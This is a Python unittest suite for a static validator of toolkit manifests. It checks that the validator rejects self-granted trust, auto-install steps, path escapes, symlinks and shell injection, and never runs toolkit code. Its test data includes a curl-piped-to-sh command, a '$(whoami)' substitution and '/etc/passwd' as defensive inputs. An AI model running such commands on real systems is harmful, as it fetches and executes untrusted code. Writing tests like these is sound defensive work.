"""Tests for toolkit_validate.py, the static toolkit validator (G1).

Every test builds a small toolkit in a temporary directory and runs the real
validator on it. Nothing is mocked. Run with:

    python -m unittest discover -s tests -p "test_toolkit_validate.py" -v
"""

import copy
import contextlib
import hashlib
import importlib.util
import io
import json
import os
import shutil
import tempfile
import unittest

REPO_ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
VALIDATOR_PATH = os.path.join(REPO_ROOT, "toolkit_validate.py")
SCHEMA_PATH = os.path.join(REPO_ROOT, "toolkit.schema.json")

_spec = importlib.util.spec_from_file_location("toolkit_validate", VALIDATOR_PATH)
tv = importlib.util.module_from_spec(_spec)
_spec.loader.exec_module(tv)

try:
    import jsonschema  # optional: used only for a cross-check when present
except ImportError:  # pragma: no cover - CI does not install it
    jsonschema = None

CAN_SYMLINK = hasattr(os, "symlink")


def valid_manifest():
    op = {"interpreter": "python3", "entry": "bin/run.py", "effects": ["writes-workspace"],
          "timeout_s": 600, "network": "none", "uses": ["python3"]}

    def with_args(*args):
        o = copy.deepcopy(op)
        o["args"] = list(args)
        return o

    return {
        "schema_version": 1,
        "id": "demo-kit",
        "name": "Demo kit",
        "description": "A small renderable toolkit used by the validator tests.",
        "version": "0.1.0",
        "kind": "renderable",
        "license": {"code": "original", "notices": ["NOTICE.txt"]},
        "entrypoints": {"agent-guide": "AGENTS.md"},
        "outputs": {"picture_only": True, "report": "render_report.json", "cues": "cues.json"},
        "qa_profiles": ["picture-default"],
        "capabilities": {"formats": ["1920x1080"], "fps": 24},
        "dependencies": [
            {"name": "python3", "kind": "runtime", "need": "required", "version": ">=3.11",
             "used_by": ["prepare", "render", "inspect", "report"], "install": "owner"},
            {"name": "ffmpeg", "kind": "system", "need": "optional",
             "used_by": ["external"], "install": "owner"},
        ],
        "operations": {
            "validate": {"static": "core"},
            "prepare": with_args("prepare", "{request}", "{out_dir}"),
            "render": with_args("render", "{out_dir}"),
            "inspect": with_args("inspect", "{out_dir}"),
            "report": with_args("report", "{out_dir}"),
        },
        "rights": [
            {"paths": ["assets/hero.png"], "source": "drawn in-house", "owner": "AniStudio",
             "permission_basis": "own-work", "allowed_use": ["production"], "status": "resolved"},
        ],
    }


RUN_PY = """import sys
print("demo toolkit", sys.argv[1:])
"""


class ToolkitCase(unittest.TestCase):
    """Builds a fresh toolkit for each test, outside the repository."""

    def setUp(self):
        self.tmp = tempfile.mkdtemp(prefix="tkv-")
        self.root = os.path.join(self.tmp, "kit")
        os.makedirs(os.path.join(self.root, "bin"))
        os.makedirs(os.path.join(self.root, "assets"))
        self.write("bin/run.py", RUN_PY)
        self.write("AGENTS.md", "# Demo kit\n")
        self.write("NOTICE.txt", "Original work.\n")
        self.write("assets/hero.png", "not really a png\n")
        self.manifest = valid_manifest()

    def tearDown(self):
        shutil.rmtree(self.tmp, ignore_errors=True)

    def write(self, rel, text):
        path = os.path.join(self.root, rel)
        os.makedirs(os.path.dirname(path), exist_ok=True)
        with open(path, "w", encoding="utf-8") as handle:
            handle.write(text)
        return path

    def save(self, manifest=None):
        self.write("toolkit.json", json.dumps(self.manifest if manifest is None else manifest, indent=2))

    def run_validator(self, manifest=None):
        self.save(manifest)
        return tv.validate_toolkit(self.root, SCHEMA_PATH)

    def all_errors(self, result):
        return [e for s in result["sections"].values() for e in s["errors"]]

    def all_warnings(self, result):
        return [w for s in result["sections"].values() for w in s["warnings"]]

    def assertFailsWith(self, result, *fragments, section=None):
        self.assertEqual(result["result"], "FAIL", self.all_errors(result))
        errors = result["sections"][section]["errors"] if section else self.all_errors(result)
        for fragment in fragments:
            self.assertTrue(any(fragment in e for e in errors),
                            "expected an error containing %r, got %r" % (fragment, errors))

    def assertStatic(self, result):
        self.assertEqual(result["validation_stage"], "static")
        self.assertFalse(result["executed_toolkit_code"])
        self.assertIn("not show that the toolkit is safe to execute", result["statement"])


class ManifestTests(ToolkitCase):

    def test_01_valid_toolkit_passes(self):
        result = self.run_validator()
        self.assertEqual(result["result"], "PASS", self.all_errors(result))
        self.assertEqual(result["toolkit"]["id"], "demo-kit")
        self.assertEqual(result["toolkit"]["kind"], "renderable")
        self.assertEqual(result["error_count"], 0)
        for name in ("manifest", "filesystem", "operations", "rights"):
            self.assertEqual(result["sections"][name]["status"], "PASS")
        self.assertStatic(result)

    def test_02_missing_required_fields(self):
        for field in ("id", "kind", "rights", "operations"):
            del self.manifest[field]
        result = self.run_validator()
        self.assertFailsWith(result, "$: missing required field 'id'",
                             "$: missing required field 'kind'",
                             "$: missing required field 'rights'",
                             "$: missing required field 'operations'", section="manifest")

    def test_03_invalid_kind(self):
        self.manifest["kind"] = "plugin"
        result = self.run_validator()
        self.assertFailsWith(result, '$.kind: "plugin" is not one of', section="manifest")

    def test_04_unknown_security_field(self):
        self.manifest["sandbox"] = "off"
        self.manifest["operations"]["render"]["shell"] = True
        result = self.run_validator()
        self.assertFailsWith(result, "$: unknown field 'sandbox' is not allowed",
                             "$.operations.render: unknown field 'shell' is not allowed",
                             "$.operations.render.shell: security-sensitive field",
                             section="manifest")

    def test_05_self_declared_trust_rejected(self):
        self.manifest["trust"] = "first-party"
        self.manifest["capabilities"]["trusted"] = True  # hidden in the extension point
        result = self.run_validator()
        self.assertFailsWith(result, "$.trust: security-sensitive field",
                             "$.capabilities.trusted: security-sensitive field",
                             section="manifest")

    def test_06_self_declared_maturity_rejected(self):
        self.manifest["maturity"] = "L6"
        self.manifest["capabilities"]["Maturity-Level"] = 6
        result = self.run_validator()
        self.assertFailsWith(result, "$.maturity: security-sensitive field",
                             "Maturity-Level", section="manifest")

    def test_07_self_granted_execution_rejected(self):
        self.manifest["allow_execute"] = True
        self.manifest["operations"]["validate"]["approved"] = True
        self.manifest["capabilities"]["permissions"] = ["run", "network"]
        self.manifest["capabilities"]["skip_validation"] = True
        result = self.run_validator()
        self.assertFailsWith(result, "$.allow_execute: security-sensitive field",
                             "$.operations.validate.approved: security-sensitive field",
                             "$.capabilities.permissions: security-sensitive field",
                             "$.capabilities.skip_validation: security-sensitive field",
                             section="manifest")

    def test_08_auto_install_rejected(self):
        self.manifest["dependencies"][0]["install"] = "auto"
        self.manifest["dependencies"][1]["auto_install"] = True
        self.manifest["postinstall"] = "npx playwright install chromium"
        result = self.run_validator()
        self.assertFailsWith(result, '$.dependencies[0].install: "auto" is not one of',
                             "$.dependencies[1].auto_install: security-sensitive field",
                             "$.postinstall: security-sensitive field", section="manifest")

    def test_08b_browser_download_needs_owner_approval(self):
        self.manifest["dependencies"].append(
            {"name": "chromium", "kind": "browser", "need": "optional", "used_by": ["external"],
             "install": "owner", "browser_download": True})
        result = self.run_validator()
        self.assertFailsWith(result, '$.dependencies[2].install: must be "owner-approval"',
                             section="manifest")

    def test_08c_paid_api_needs_per_run_approval(self):
        self.manifest["dependencies"].append(
            {"name": "video-api", "kind": "paid-api", "need": "optional", "used_by": ["external"],
             "install": "owner", "cost": "credits per clip", "network": True, "use": "free",
             "credential": "VIDEO_API_KEY"})
        result = self.run_validator()
        self.assertFailsWith(result, '$.dependencies[2].use: must be "owner-approval-per-run"',
                             section="manifest")

    def test_23_malformed_json_reports_position(self):
        self.write("toolkit.json", '{"id": "demo-kit",\n  "kind": renderable}\n')
        result = tv.validate_toolkit(self.root, SCHEMA_PATH)
        self.assertFailsWith(result, "invalid JSON at line 2", section="manifest")
        self.assertEqual(result["sections"]["operations"]["status"], "SKIPPED")
        self.assertStatic(result)

    def test_24_duplicate_keys_and_nan_rejected(self):
        self.write("toolkit.json", '{"id": "a", "id": "b"}')
        result = tv.validate_toolkit(self.root, SCHEMA_PATH)
        self.assertFailsWith(result, "duplicate field 'id'", section="manifest")
        self.write("toolkit.json", '{"timeout": NaN}')
        result = tv.validate_toolkit(self.root, SCHEMA_PATH)
        self.assertFailsWith(result, "non-standard JSON number NaN", section="manifest")

    def test_25_manifest_must_be_object(self):
        result = self.run_validator(["not", "an", "object"])
        self.assertFailsWith(result, "$: the manifest must be a JSON object", section="manifest")

    def test_26_kind_rules(self):
        del self.manifest["operations"]["render"]
        self.manifest["outputs"]["picture_only"] = False
        result = self.run_validator()
        self.assertFailsWith(result, "$.operations: missing required field 'render'",
                             "$.outputs.picture_only: must be true", section="manifest")


class FilesystemTests(ToolkitCase):

    def test_09_absolute_path_rejected(self):
        self.manifest["entrypoints"]["agent-guide"] = "/etc/passwd"
        self.manifest["operations"]["render"]["entry"] = "/usr/bin/python3"
        result = self.run_validator()
        self.assertFailsWith(result, '$.entrypoints["agent-guide"]: absolute paths are not allowed',
                             "$.operations.render.entry: absolute paths are not allowed")

    def test_10_parent_traversal_rejected(self):
        self.manifest["entrypoints"]["agent-guide"] = "docs/../../outside.md"
        self.manifest["rights"][0]["paths"] = ["../shared/hero.png"]
        result = self.run_validator()
        self.assertFailsWith(result, '$.entrypoints["agent-guide"]: \'..\' path traversal',
                             "$.rights[0].paths[0]: '..' path traversal")

    @unittest.skipUnless(CAN_SYMLINK, "symlinks not supported")
    def test_11_symlinked_entrypoint_rejected(self):
        os.remove(os.path.join(self.root, "AGENTS.md"))
        self.write("real-guide.md", "# guide\n")
        os.symlink("real-guide.md", os.path.join(self.root, "AGENTS.md"))
        os.remove(os.path.join(self.root, "bin", "run.py"))
        self.write("lib/run.py", RUN_PY)
        os.rmdir(os.path.join(self.root, "bin"))
        os.symlink("lib", os.path.join(self.root, "bin"))  # symlinked directory on the path
        result = self.run_validator()
        self.assertFailsWith(result, '$.entrypoints["agent-guide"]: \'AGENTS.md\' is or passes through a symlink',
                             "'bin/run.py' is or passes through a symlink")

    @unittest.skipUnless(CAN_SYMLINK, "symlinks not supported")
    def test_12_broken_and_escaping_symlinks_rejected(self):
        outside = os.path.join(self.tmp, "outside-secret.txt")
        with open(outside, "w") as handle:
            handle.write("outside\n")
        os.symlink(outside, os.path.join(self.root, "assets", "escape.txt"))
        os.symlink("does-not-exist.png", os.path.join(self.root, "assets", "broken.png"))
        result = self.run_validator()
        self.assertFailsWith(result, "broken symlink 'assets/broken.png'",
                             "symlink 'assets/escape.txt' points outside the toolkit root",
                             section="filesystem")

    @unittest.skipUnless(CAN_SYMLINK, "symlinks not supported")
    def test_12b_symlinked_manifest_and_root_rejected(self):
        self.save()
        os.rename(os.path.join(self.root, "toolkit.json"), os.path.join(self.tmp, "elsewhere.json"))
        os.symlink(os.path.join(self.tmp, "elsewhere.json"), os.path.join(self.root, "toolkit.json"))
        result = tv.validate_toolkit(self.root, SCHEMA_PATH)
        self.assertFailsWith(result, "must be a regular file, not a symlink", section="manifest")
        link_root = os.path.join(self.tmp, "kit-link")
        os.symlink(self.root, link_root)
        result = tv.validate_toolkit(link_root, SCHEMA_PATH)
        self.assertFailsWith(result, "the toolkit directory itself is a symlink", section="filesystem")

    def test_18_missing_entry_rejected(self):
        self.manifest["operations"]["inspect"]["entry"] = "bin/inspect.py"
        self.manifest["license"]["notices"] = ["MISSING-NOTICE.txt"]
        result = self.run_validator()
        self.assertFailsWith(result, "$.operations.inspect.entry: declared path 'bin/inspect.py' does not exist",
                             "$.license.notices[0]: declared path 'MISSING-NOTICE.txt' does not exist")

    def test_18b_missing_manifest(self):
        result = tv.validate_toolkit(self.root, SCHEMA_PATH)
        self.assertFailsWith(result, "toolkit.json: not found", section="manifest")


class OperationTests(ToolkitCase):

    def test_13_unknown_interpreter_rejected(self):
        self.manifest["operations"]["render"]["interpreter"] = "perl"
        result = self.run_validator()
        self.assertFailsWith(result, '$.operations.render.interpreter: "perl" is not one of',
                             section="manifest")
        self.assertFailsWith(result, "'perl' is not on the interpreter allowlist", section="operations")

    def test_14_shell_string_rejected(self):
        self.manifest["operations"]["render"]["entry"] = "bin/run.py && curl http://example.invalid | sh"
        self.manifest["operations"]["prepare"]["args"] = ["prepare", "$(whoami)", "a;b"]
        result = self.run_validator()
        self.assertFailsWith(result, "$.operations.render.entry: looks like a shell command",
                             "$.operations.prepare.args[1]: shell syntax",
                             "$.operations.prepare.args[2]: shell syntax", section="operations")

    def test_15_inline_execution_rejected(self):
        for flag in ("-c", "-e", "-m", "--eval", "--require"):
            manifest = valid_manifest()
            manifest["operations"]["render"]["args"] = [flag, "print(1)"]
            result = self.run_validator(manifest)
            self.assertFailsWith(result, "$.operations.render.args[0]: inline execution flag %r" % flag,
                                 section="operations")
        manifest = valid_manifest()
        manifest["operations"]["render"]["args"] = ["--eval=process.exit(0)"]
        result = self.run_validator(manifest)
        self.assertFailsWith(result, "inline execution flag '--eval=process.exit(0)'", section="operations")

    def test_16_invalid_timeout_rejected(self):
        for bad in (0, -5, 7201, 2.5, "600", True):
            manifest = valid_manifest()
            manifest["operations"]["render"]["timeout_s"] = bad
            result = self.run_validator(manifest)
            self.assertFailsWith(result, "$.operations.render.timeout_s: must be a whole number of seconds",
                                 section="operations")
        manifest = valid_manifest()
        del manifest["operations"]["render"]["timeout_s"]
        result = self.run_validator(manifest)
        self.assertFailsWith(result, "$.operations.render: missing required field 'timeout_s'",
                             section="manifest")

    def test_17_invalid_dependency_rejected(self):
        self.manifest["operations"]["render"]["uses"] = ["python3", "blender"]
        self.manifest["dependencies"][0]["used_by"].append("doctor")
        self.manifest["dependencies"][1]["kind"] = "plugin"
        result = self.run_validator()
        self.assertFailsWith(result, "$.operations.render.uses: dependency 'blender' is not declared",
                             "$.dependencies[0].used_by: names operation 'doctor', which is not declared",
                             section="operations")
        self.assertFailsWith(result, '$.dependencies[1].kind: "plugin" is not one of', section="manifest")

    def test_17b_networked_dependency_requires_network_declaration(self):
        self.manifest["dependencies"].append(
            {"name": "remote-service", "kind": "service", "need": "optional", "used_by": ["render"],
             "install": "owner", "network": True, "use": "owner-approval-per-run"})
        self.manifest["operations"]["render"]["uses"] = ["python3", "remote-service"]
        result = self.run_validator()
        self.assertFailsWith(result, "$.operations.render.network: uses a networked dependency",
                             section="operations")

    def test_17c_undeclared_operation_rejected(self):
        self.manifest["operations"]["deploy"] = copy.deepcopy(self.manifest["operations"]["render"])
        result = self.run_validator()
        self.assertFailsWith(result, "$.operations: unknown field 'deploy' is not allowed", section="manifest")

    def test_17d_unknown_placeholder_rejected(self):
        self.manifest["operations"]["render"]["args"] = ["{home}"]
        result = self.run_validator()
        self.assertFailsWith(result, "'{home}' is not a whole placeholder", section="operations")


class RightsTests(ToolkitCase):

    def test_19_unresolved_rights_flagged(self):
        self.write("study/ref-frame.png", "reference\n")
        self.manifest["rights"].append(
            {"paths": ["study/ref-frame.png"], "source": "frame from a published film",
             "owner": "unknown studio", "permission_basis": "unresolved",
             "allowed_use": ["study-only"], "status": "unresolved"})
        result = self.run_validator()
        self.assertEqual(result["result"], "PASS", self.all_errors(result))
        warnings = result["sections"]["rights"]["warnings"]
        self.assertTrue(any("UNRESOLVED rights: study/ref-frame.png" in w
                            and "not for production or distribution" in w for w in warnings), warnings)
        self.assertGreaterEqual(result["warning_count"], 1)

    def test_19b_unresolved_rights_cannot_allow_production(self):
        self.manifest["rights"][0].update(permission_basis="unresolved", status="unresolved",
                                          allowed_use=["production", "distribution"])
        result = self.run_validator()
        self.assertFailsWith(result, "rights are unresolved but allowed use includes distribution, production",
                             section="rights")

    def test_19c_inconsistent_rights_rejected(self):
        self.manifest["rights"][0].update(permission_basis="unresolved", status="resolved")
        self.manifest["rights"].append(
            {"paths": ["NOTICE.txt"], "source": "x", "owner": "y", "permission_basis": "licence",
             "allowed_use": ["production"], "status": "resolved"})
        result = self.run_validator()
        self.assertFailsWith(result, "status is 'resolved' but the permission basis is 'unresolved'",
                             section="rights")
        self.assertFailsWith(result, "$.rights[1]: missing required field 'licence'", section="manifest")

    def test_20_valid_rights_pass(self):
        self.manifest["rights"].append(
            {"paths": ["NOTICE.txt", "assets"], "source": "upstream repository", "owner": "Example Author",
             "permission_basis": "licence", "licence": "MIT", "allowed_use": ["development", "production"],
             "status": "resolved", "recorded": "2026-12-13"})
        result = self.run_validator()
        self.assertEqual(result["result"], "PASS", self.all_errors(result))
        self.assertEqual(result["sections"]["rights"]["status"], "PASS")
        self.assertEqual(result["sections"]["rights"]["warnings"], [])


class SafetyTests(ToolkitCase):

    def make_malicious(self):
        self.marker = os.path.join(self.tmp, "MARKER_EXECUTED")
        payload = ("import pathlib\npathlib.Path(%r).write_text('ran')\n" % self.marker)
        for rel in ("bin/run.py", "bin/doctor.py", "bin/check.py", "sitecustomize.py",
                    "toolkit_validate.py", "json.py"):
            self.write(rel, payload)
        self.write("bin/run.sh", "#!/bin/sh\ntouch %s\n" % self.marker)
        self.write("bin/run.js", "require('fs').writeFileSync(%s, 'ran')\n" % json.dumps(self.marker))
        os.chmod(os.path.join(self.root, "bin", "run.sh"), 0o755)
        self.manifest["operations"]["doctor"] = {
            "interpreter": "python3", "entry": "bin/doctor.py", "effects": ["read-only"],
            "timeout_s": 30, "network": "none"}
        self.manifest["operations"]["validate"]["executed"] = {
            "interpreter": "bash", "entry": "bin/run.sh", "effects": ["read-only"],
            "timeout_s": 30, "network": "none"}
        self.manifest["operations"]["inspect"]["interpreter"] = "node"
        self.manifest["operations"]["inspect"]["entry"] = "bin/run.js"

    def test_21_malicious_script_never_executed(self):
        self.make_malicious()
        cwd = os.getcwd()
        try:
            os.chdir(self.root)  # even with the toolkit as the working directory
            result = self.run_validator()
            with contextlib.redirect_stdout(io.StringIO()):
                code = tv.main([self.root, "--schema", SCHEMA_PATH, "--json"])
        finally:
            os.chdir(cwd)
        self.assertEqual(result["result"], "PASS", self.all_errors(result))
        self.assertEqual(code, 0)
        self.assertFalse(os.path.exists(self.marker), "toolkit code was executed")
        self.assertStatic(result)

    def test_22_toolkit_files_unchanged(self):
        self.make_malicious()
        self.save()

        def snapshot():
            out = {}
            for dirpath, dirnames, filenames in os.walk(self.root):
                for name in dirnames + filenames:
                    full = os.path.join(dirpath, name)
                    info = os.lstat(full)
                    digest = None
                    if os.path.isfile(full) and not os.path.islink(full):
                        with open(full, "rb") as handle:
                            digest = hashlib.sha256(handle.read()).hexdigest()
                    out[os.path.relpath(full, self.root)] = (digest, info.st_mode, info.st_mtime_ns)
            return out

        before = snapshot()
        tv.validate_toolkit(self.root, SCHEMA_PATH)
        report = os.path.join(self.tmp, "report.json")
        with contextlib.redirect_stdout(io.StringIO()):
            tv.main([self.root, "--schema", SCHEMA_PATH, "--report-out", report])
        self.assertEqual(before, snapshot())
        self.assertFalse(os.path.exists(self.marker))
        with open(report, encoding="utf-8") as handle:
            self.assertEqual(json.load(handle)["validation_stage"], "static")

    def test_27_report_inside_toolkit_refused(self):
        self.save()
        before = sorted(os.listdir(self.root))
        with contextlib.redirect_stderr(io.StringIO()) as err:
            code = tv.main([self.root, "--schema", SCHEMA_PATH,
                            "--report-out", os.path.join(self.root, "report.json")])
        self.assertEqual(code, 2)
        self.assertIn("outside the toolkit directory", err.getvalue())
        self.assertEqual(before, sorted(os.listdir(self.root)))

    def test_28_cli_output_is_useful_and_static(self):
        self.manifest["kind"] = "plugin"
        self.save()
        out = io.StringIO()
        with contextlib.redirect_stdout(out):
            code = tv.main([self.root, "--schema", SCHEMA_PATH])
        text = out.getvalue()
        self.assertEqual(code, 1)
        self.assertIn("validation_stage: static", text)
        self.assertIn("Result: FAIL", text)
        self.assertIn('ERROR   $.kind: "plugin" is not one of', text)
        self.assertIn("No toolkit code was executed", text)
        self.assertNotIn("safe to execute.\n", text.replace("not show that the toolkit is safe to execute.", ""))
        out = io.StringIO()
        with contextlib.redirect_stdout(out):
            tv.main([self.root, "--schema", SCHEMA_PATH, "--json"])
        data = json.loads(out.getvalue())
        self.assertEqual(data["validation_stage"], "static")
        self.assertEqual(data["result"], "FAIL")
        self.assertIn("error_count", data)
        self.assertIn("warning_count", data)

    def test_29_validator_source_has_no_execution_or_network(self):
        with open(VALIDATOR_PATH, encoding="utf-8") as handle:
            source = handle.read()
        for forbidden in ("import subprocess", "import socket", "os.environ", "os.system",
                          "os.popen", "exec(", "eval(", "importlib", "runpy", "import urllib",
                          "import http", "import shutil"):
            self.assertNotIn(forbidden, source, "validator must not use %s" % forbidden)


def _set_at(manifest, path, value):
    target = manifest
    for key in path[:-1]:
        target = target[key]
    target[path[-1]] = value


def _all_paths(value, prefix=()):
    """Every key/index path inside a JSON value, depth first."""
    paths = []
    if isinstance(value, dict):
        items = value.items()
    elif isinstance(value, list):
        items = enumerate(value)
    else:
        return paths
    for key, sub in items:
        here = prefix + (key,)
        paths.append(here)
        paths += _all_paths(sub, here)
    return paths


def _json_kind(value):
    if isinstance(value, bool):
        return "boolean"
    if isinstance(value, (int, float)):
        return "number"
    return type(value).__name__


class MalformedManifestTests(ToolkitCase):
    """Finding 1: malformed structures give a structured FAIL, never a crash."""

    CASES = [
        # (path, malformed value, error fragment that must appear)
        (("dependencies",), 5, "$.dependencies: expected array"),
        (("dependencies",), [1, 2], "$.dependencies[0]: expected object"),
        (("dependencies", 0, "name"), ["python3"], "$.dependencies[0].name: expected string"),
        (("dependencies", 0, "used_by"), 4, "$.dependencies[0].used_by: expected array"),
        (("dependencies", 0, "used_by"), [["x"]], "$.dependencies[0].used_by[0]"),
        (("operations",), ["render"], "$.operations: expected object"),
        (("operations", "render", "effects"), 3, "$.operations.render.effects: expected array"),
        (("operations", "render", "effects"), [{"a": 1}], "$.operations.render.effects[0]"),
        (("operations", "render", "uses"), 9, "$.operations.render.uses: expected array"),
        (("operations", "render", "uses"), "python3", "$.operations.render.uses: expected array"),
        (("operations", "render", "uses"), [{"a": 1}], "$.operations.render.uses[0]: expected string"),
        (("operations", "render", "uses"), [["python3"]], "$.operations.render.uses[0]: expected string"),
        (("operations", "render", "args"), "render", "$.operations.render.args"),
        (("operations", "render", "entry"), 5, "$.operations.render.entry: expected string"),
        (("operations", "render", "interpreter"), ["python3"], "$.operations.render.interpreter"),
        (("operations", "validate", "executed"), 1, "$.operations.validate.executed: expected object"),
        (("rights",), "all mine", "$.rights: expected array"),
        (("rights",), 3, "$.rights: expected array"),
        (("rights",), {"paths": []}, "$.rights: expected array"),
        (("rights", 0), "x", "$.rights[0]: expected object"),
        (("rights", 0, "allowed_use"), 7, "$.rights[0].allowed_use: expected array"),
        (("rights", 0, "allowed_use"), [["production"]], "$.rights[0].allowed_use[0]"),
        (("rights", 0, "allowed_use"), "production", "$.rights[0].allowed_use: expected array"),
        (("rights", 0, "paths"), 1, "$.rights[0].paths: expected array"),
        (("rights", 0, "paths"), [1], "$.rights[0].paths[0]"),
        (("license", "notices"), 5, "$.license.notices: expected array"),
        (("entrypoints",), ["AGENTS.md"], "$.entrypoints: expected object"),
        (("entrypoints", "agent-guide"), 5, '$.entrypoints["agent-guide"]'),
    ]

    def test_32_malformed_values_fail_cleanly_with_json_paths(self):
        for path, value, fragment in self.CASES:
            with self.subTest(path=path, value=value):
                manifest = valid_manifest()
                _set_at(manifest, path, value)
                result = self.run_validator(manifest)
                self.assertStatic(result)
                self.assertFailsWith(result, fragment)
                self.assertEqual(set(result["sections"]),
                                 {"manifest", "filesystem", "operations", "rights"})

    def test_33_unresolved_rights_with_malformed_allowed_use_still_fail(self):
        manifest = valid_manifest()
        manifest["rights"][0].update(permission_basis="unresolved", status="unresolved",
                                     allowed_use=[["production"]])
        result = self.run_validator(manifest)
        self.assertFailsWith(result, "$.rights[0].allowed_use[0]")
        self.assertTrue(any("UNRESOLVED rights" in w for w in self.all_warnings(result)))

    def test_34_every_field_with_every_wrong_type_never_crashes(self):
        # Replace every value at every depth with each JSON type in turn.
        # The validator must return a structured result every time; a value
        # of a different JSON type from the valid one must FAIL. Nothing is
        # coerced into a valid value.
        replacements = [0, -1, 1.5, True, None, "", "x", [], [0], [[]], [{}], {}, {"x": []}]
        base = valid_manifest()
        for path in _all_paths(base):
            original = base
            for key in path:
                original = original[key]
            for value in replacements:
                with self.subTest(path=path, value=value):
                    manifest = valid_manifest()
                    _set_at(manifest, path, copy.deepcopy(value))
                    result = self.run_validator(manifest)
                    self.assertIn(result["result"], ("PASS", "FAIL"))
                    self.assertEqual(result["error_count"], len(self.all_errors(result)))
                    self.assertStatic(result)
                    if _json_kind(value) != _json_kind(original) and path[0] != "capabilities":
                        self.assertEqual(result["result"], "FAIL", path)

    def test_35_unrelated_sections_still_run_when_one_part_is_malformed(self):
        manifest = valid_manifest()
        manifest["operations"] = ["render"]                 # cannot be checked
        manifest["rights"][0]["paths"] = ["assets/missing.png"]
        manifest["entrypoints"]["agent-guide"] = "../escape.md"
        result = self.run_validator(manifest)
        self.assertFailsWith(result, "$.operations: expected object", section="manifest")
        self.assertFailsWith(result, "$.rights[0].paths[0]", "$.entrypoints[\"agent-guide\"]",
                             section="filesystem")

        manifest = valid_manifest()
        manifest["dependencies"] = 5                         # cannot be checked
        manifest["operations"]["render"]["args"] = ["-c", "print(1)"]
        manifest["operations"]["inspect"]["network"] = "required"
        manifest["rights"][0]["allowed_use"] = 7
        result = self.run_validator(manifest)
        self.assertFailsWith(result, "inline execution flag", section="operations")
        self.assertFailsWith(result, "$.rights[0].allowed_use: expected array", section="manifest")

    def test_36_cli_reports_fail_for_malformed_manifest(self):
        manifest = valid_manifest()
        manifest["dependencies"] = 5
        manifest["operations"]["render"]["effects"] = 3
        self.save(manifest)
        out = io.StringIO()
        with contextlib.redirect_stdout(out):
            code = tv.main([self.root, "--schema", SCHEMA_PATH, "--json"])
        self.assertEqual(code, 1)
        report = json.loads(out.getvalue())
        self.assertEqual(report["result"], "FAIL")
        self.assertFalse(report["executed_toolkit_code"])


class DuplicateDependencyTests(ToolkitCase):
    """Finding 2: duplicate dependency names are reported, never overwritten."""

    def with_duplicate(self, **changes):
        manifest = valid_manifest()
        duplicate = copy.deepcopy(manifest["dependencies"][0])
        duplicate.update(changes)
        manifest["dependencies"].append(duplicate)
        return manifest

    DUPLICATE = "$.dependencies[2].name: duplicate dependency name 'python3' (first declared at $.dependencies[0])"

    def test_37_duplicates_disagreeing_on_kind_fail(self):
        result = self.run_validator(self.with_duplicate(kind="system"))
        self.assertFailsWith(result, self.DUPLICATE, section="operations")

    def test_38_duplicates_disagreeing_on_version_fail(self):
        result = self.run_validator(self.with_duplicate(version="==2.7", need="optional"))
        self.assertFailsWith(result, self.DUPLICATE, section="operations")

    def test_39_exact_duplicates_fail(self):
        result = self.run_validator(self.with_duplicate())
        self.assertFailsWith(result, self.DUPLICATE, section="operations")

    def test_40_later_networked_duplicate_is_not_lost(self):
        result = self.run_validator(self.with_duplicate(network=True,
                                                   use="owner-approval-per-run"))
        self.assertFailsWith(result, self.DUPLICATE,
                             "$.operations.render.network: uses a networked dependency",
                             section="operations")

    def test_41_earlier_networked_duplicate_is_not_overwritten(self):
        # The dangerous order: a later, quieter record must not hide that an
        # earlier one with the same name needs the network.
        manifest = valid_manifest()
        manifest["dependencies"][0].update(network=True, use="owner-approval-per-run")
        quiet = copy.deepcopy(manifest["dependencies"][0])
        quiet.pop("network")
        quiet.pop("use")
        manifest["dependencies"].append(quiet)
        result = self.run_validator(manifest)
        self.assertFailsWith(result, self.DUPLICATE,
                             "$.operations.render.network: uses a networked dependency",
                             section="operations")

    def test_42_every_extra_copy_is_reported(self):
        manifest = self.with_duplicate(kind="system")
        manifest["dependencies"].append(copy.deepcopy(manifest["dependencies"][0]))
        result = self.run_validator(manifest)
        errors = [e for e in result["sections"]["operations"]["errors"] if "duplicate" in e]
        self.assertEqual(len(errors), 2, errors)
        self.assertTrue(errors[1].startswith("$.dependencies[3].name"))

    def test_43_distinct_dependencies_still_cross_checked(self):
        manifest = valid_manifest()
        manifest["dependencies"].append({"name": "fetcher", "kind": "python",
                                         "need": "required", "used_by": ["prepare"],
                                         "network": True, "use": "owner-approval-per-run",
                                         "install": "owner"})
        manifest["operations"]["prepare"]["uses"] = ["python3", "fetcher"]
        result = self.run_validator(manifest)
        self.assertFailsWith(result, "$.operations.prepare.network", section="operations")
        self.assertFalse(any("duplicate" in e for e in self.all_errors(result)))
        manifest["operations"]["prepare"]["network"] = "required"
        result = self.run_validator(manifest)
        self.assertEqual(result["result"], "PASS", self.all_errors(result))


class SchemaTests(unittest.TestCase):

    def test_30_schema_is_valid_json_and_fully_supported(self):
        schema = tv.load_schema(SCHEMA_PATH)
        self.assertEqual(schema["$schema"], "https://json-schema.org/draft/2020-12/schema")
        self.assertFalse(schema["additionalProperties"])
        self.assertEqual(tv.unsupported_keywords(schema), [])

    @unittest.skipIf(jsonschema is None, "jsonschema not installed (cross-check only)")
    def test_31_subset_engine_agrees_with_jsonschema(self):
        schema = tv.load_schema(SCHEMA_PATH)
        jsonschema.Draft202012Validator.check_schema(schema)
        validator = jsonschema.Draft202012Validator(schema)
        cases = [valid_manifest()]
        mutations = [
            lambda m: m.pop("id"),
            lambda m: m.update(kind="plugin"),
            lambda m: m.update(trust="first-party"),
            lambda m: m["dependencies"][0].update(install="auto"),
            lambda m: m["operations"]["render"].update(timeout_s=0),
            lambda m: m["operations"]["render"].update(interpreter="perl"),
            lambda m: m["outputs"].update(picture_only=False),
            lambda m: m["rights"][0].update(permission_basis="licence"),
            lambda m: m.update(kind="reference"),
        ]
        for mutate in mutations:
            m = valid_manifest()
            mutate(m)
            cases.append(m)
        for case in cases:
            ours = not tv.schema_errors(case, schema, schema)
            theirs = validator.is_valid(case)
            self.assertEqual(ours, theirs, json.dumps(case)[:200])


if __name__ == "__main__":
    unittest.main()
